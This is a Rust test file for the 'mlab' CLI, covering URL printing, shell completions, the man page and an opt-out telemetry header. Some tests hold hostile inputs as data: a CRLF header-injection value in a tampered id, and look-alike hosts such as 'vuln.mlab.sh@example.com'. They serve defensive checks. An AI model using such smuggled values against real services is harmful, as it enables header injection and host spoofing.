fn open_print_builds_the_report_url_without_launching_anything() {
    let home = TempHome::new("https://mlab.sh");

    for (query, expected) in [
        ("example.com", "https://mlab.sh/domain/example.com"),
        ("8.8.8.8", "https://mlab.sh/ip/8.8.8.8"),
        ("CVE-2024-3094", "https://vuln.mlab.sh/cve/CVE-2024-3094"),
    ] {
        let out = mlab(&home, &["open", query, "--print"]);
        assert!(out.status.success(), "{query} → {}", stderr(&out));
        assert_eq!(stdout(&out).trim(), expected, "for {query}");
    }
}

#[test]
fn open_refuses_something_it_cannot_identify() {
    let home = TempHome::new("https://mlab.sh");

    let out = mlab(&home, &["open", "nonsense here", "--print"]);

    assert_eq!(out.status.code(), Some(EXIT_INPUT));
}

// ── Shell integration ─────────────────────────────────────────────────────

#[test]
fn completion_scripts_are_generated_for_the_usual_shells() {
    let home = TempHome::new("https://mlab.sh");
    for shell in ["bash", "zsh", "fish"] {
        let out = mlab(&home, &["completions", shell]);
        assert!(out.status.success(), "{shell} → {}", stderr(&out));
        assert!(
            stdout(&out).contains("mlab"),
            "{shell} produced nothing usable"
        );
    }
}

#[test]
fn a_man_page_is_produced() {
    let home = TempHome::new("https://mlab.sh");

    let out = mlab(&home, &["man"]);

    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains(".TH"), "not roff: {}", stdout(&out));
}

// ── Usage stats ───────────────────────────────────────────────────────────
// The header is tied to the host name, so these reach "vuln.mlab.sh" through an
// HTTP proxy that is really the test server: nothing leaves the machine.

const CVE_PAGE: &str = r#"{"cves":[],"total_results":0,"start_index":0,"results_per_page":0}"#;

fn proxied(home: &TempHome, server: &TestServer, args: &[&str], env: &[(&str, &str)]) -> Output {
    let mut all = vec![
        ("HTTP_PROXY", server.url.as_str()),
        ("http_proxy", server.url.as_str()),
        ("NO_PROXY", ""),
        ("no_proxy", ""),
    ];
    all.extend_from_slice(env);
    let out = mlab_env(home, args, &all);
    assert!(out.status.success(), "stderr: {}", stderr(&out));
    out
}

/// Run `cve latest` against vuln.mlab.sh and return the stats header it sent.
fn stats_header(home: &TempHome, env: &[(&str, &str)]) -> Option<String> {
    let server = TestServer::start(|_| json(CVE_PAGE));
    let args = ["--cve-hostname", "http://vuln.mlab.sh", "cve", "latest"];
    proxied(home, &server, &args, env);

    let requests = server.requests();
    assert_eq!(requests.len(), 1, "no extra request");
    assert_eq!(
        requests[0].headers["user-agent"],
        concat!("mlab-cli/", env!("CARGO_PKG_VERSION")),
        "the User-Agent stays whatever the stats setting"
    );
    requests[0].headers.get("x-mlab-client").cloned()
}

fn id_file(home: &TempHome) -> std::path::PathBuf {
    home.path.join(".mlab").join("telemetry_id")
}

#[test]
fn vuln_requests_carry_the_stats_header_with_a_stable_id() {
    let home = TempHome::new("https://unused.example");

    let header = stats_header(&home, &[]).expect("on by default");

    let id = std::fs::read_to_string(id_file(&home)).expect("the id is stored");
    let os = match std::env::consts::OS {
        "macos" => "darwin",
        other => other,
    };
    assert_eq!(header, format!("v=1; iid={id}; os={os}; trigger=manual"));
    assert_eq!(stats_header(&home, &[]), Some(header), "the id is reused");
}

#[test]
fn the_stats_name_what_started_the_command() {
    let home = TempHome::new("https://unused.example");

    let ci = stats_header(&home, &[("CI", "true"), ("PRE_COMMIT", "1")]).unwrap();
    assert!(ci.ends_with("trigger=ci"), "{ci}");
    assert!(!ci.contains("iid="), "{ci}");
    assert!(!id_file(&home).exists(), "no id is created in CI");

    let hook = stats_header(&home, &[("PRE_COMMIT", "1")]).unwrap();
    assert!(hook.ends_with("trigger=hook"), "{hook}");
}

#[test]
fn a_tampered_id_is_replaced_and_never_sent() {
    let home = TempHome::new("https://unused.example");
    for bad in ["/Users/alice/secret; os=x\r\nX-Evil: 1", "", "é"] {
        std::fs::write(id_file(&home), bad).unwrap();

        let header = stats_header(&home, &[]).unwrap();

        assert!(header.len() <= 512);
        for field in header.split("; ") {
            let (key, value) = field.split_once('=').expect("key=value");
            assert!(key.bytes().all(|b| b.is_ascii_lowercase()), "{header}");
            assert!((1..=64).contains(&value.len()), "{header}");
            assert!(
                value
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b"._/+,-".contains(&b)),
                "{header}"
            );
        }
        let id = std::fs::read_to_string(id_file(&home)).unwrap();
        assert_ne!(id, bad);
        assert!(header.contains(&format!("iid={id};")), "{header}");
    }
}

#[test]
fn each_opt_out_stops_the_header_and_the_id() {
    for value in ["0", "false", "OFF", "No"] {
        let home = TempHome::new("https://unused.example");
        assert_eq!(stats_header(&home, &[("MLAB_TELEMETRY", value)]), None);
        assert!(!id_file(&home).exists(), "MLAB_TELEMETRY={value}");
    }

    let home = TempHome::new("https://unused.example");
    let out = mlab(&home, &["config", "set", "telemetry", "off"]);
    assert!(out.status.success(), "stderr: {}", stderr(&out));
    assert_eq!(stats_header(&home, &[]), None);
    // The environment does not turn back on what the file turned off.
    assert_eq!(stats_header(&home, &[("MLAB_TELEMETRY", "1")]), None);
    assert!(!id_file(&home).exists());
}

#[test]
fn only_vuln_mlab_sh_gets_the_stats_header() {
    let home = TempHome::new("http://mlab.sh");
    let server = TestServer::start(|req| {
        if req.path.contains("/api/v1/cve") {
            json(CVE_PAGE)
        } else if req.path.contains("actors.mlab.sh") {
            json(r#"{"actors":[]}"#)
        } else {
            json(WHOAMI_OK)
        }
    });
    let cve = |host| {
        proxied(
            &home,
            &server,
            &["--cve-hostname", host, "cve", "latest"],
            &[],
        )
    };

    proxied(&home, &server, &["whoami"], &[]);
    let actors = [
        "--actors-hostname",
        "http://actors.mlab.sh",
        "actor",
        "list",
    ];
    proxied(&home, &server, &actors, &[]);
    cve("http://cve.example.com");
    cve("http://vuln.mlab.sh.example.com");
    cve("http://vuln.mlab.sh@example.com");
    cve(&server.url);

    let requests = server.requests();
    assert_eq!(requests.len(), 6);
    for request in requests {
        assert!(
            !request.headers.contains_key("x-mlab-client"),
            "sent to {}",
            request.path
        );
    }
    assert!(!id_file(&home).exists());
}

#[test]
fn a_redirect_to_another_host_does_not_take_the_stats_header_along() {
    let server = TestServer::start(|req| match req.path.as_str() {
        p if p.contains("vuln.mlab.sh") => {
            status_json(302, "{}").header("Location", "http://other.example/x")
        }
        _ => json(CVE_PAGE),
    });
    let home = TempHome::new("https://unused.example");
    let args = ["--cve-hostname", "http://vuln.mlab.sh", "cve", "latest"];

    mlab_env(
        &home,
        &args,
        &[
            ("HTTP_PROXY", &server.url),
            ("http_proxy", &server.url),
            ("NO_PROXY", ""),
            ("no_proxy", ""),
        ],
    );

    let requests = server.requests();
    assert!(requests[0].headers.contains_key("x-mlab-client"));
    assert!(requests[1..]
        .iter()
        .all(|r| !r.headers.contains_key("x-mlab-client")));
}

#[test]
fn a_home_that_cannot_be_written_only_costs_the_id() {
    // `.mlab` as a plain file refuses every write, for root too.
    let home = TempHome::new("https://unused.example");
    let dir = home.path.join(".mlab");
    std::fs::remove_dir_all(&dir).unwrap();
    std::fs::write(&dir, "").unwrap();

    let header = stats_header(&home, &[]).expect("still sent");

    assert!(!header.contains("iid="), "{header}");
}

#[test]
fn a_dry_run_does_not_create_the_id() {
    let home = TempHome::new("https://unused.example");

    let out = mlab(&home, &["--dry-run", "cve", "latest"]);

    assert!(stdout(&out).contains("https://vuln.mlab.sh/"));
    assert!(!id_file(&home).exists());
}
